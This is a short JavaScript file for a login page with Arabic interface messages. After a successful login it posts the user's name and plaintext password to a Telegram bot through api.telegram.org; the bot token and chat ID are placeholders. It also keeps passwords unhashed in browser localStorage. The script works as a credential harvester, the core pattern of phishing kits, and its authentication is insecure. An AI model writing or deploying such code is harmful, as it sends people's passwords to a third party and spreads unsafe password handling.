const botToken = 'YOUR_BOT_TOKEN';
const chatId = 'YOUR_CHAT_ID';

function signup() {
  const username = document.getElementById('username').value;
  const password = document.getElementById('password').value;
  const messageBox = document.getElementById('message');

  if (!username || !password) {
    messageBox.textContent = 'يرجى إدخال جميع البيانات';
    return;
  }

  localStorage.setItem('account_username', username);
  localStorage.setItem('account_password', password);
  messageBox.textContent = '✅ تم إنشاء الحساب بنجاح';
}

async function login() {
  const usernameInput = document.getElementById('username').value;
  const passwordInput = document.getElementById('password').value;
  const messageBox = document.getElementById('message');

  const savedUsername = localStorage.getItem('account_username');
  const savedPassword = localStorage.getItem('account_password');

  if (usernameInput === savedUsername && passwordInput === savedPassword) {
    const message = `✅ تسجيل دخول ناجح:\n👤 المستخدم: ${usernameInput}\n🔐 كلمة المرور: ${passwordInput}`;

    const url = `https://api.telegram.org/bot${botToken}/sendMessage`;

    const response = await fetch(url, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: chatId,
        text: message,
      }),
    });

    if (response.ok) {
      messageBox.textContent = '✅ تم تسجيل الدخول وتم إرسال البيانات إلى تليجرام';
    } else {
      messageBox.textContent = '❌ حدث خطأ أثناء الإرسال إلى تليجرام';
    }
  } else {
    messageBox.textContent = '❌ اسم المستخدم أو كلمة المرور غير صحيحة';
  }
}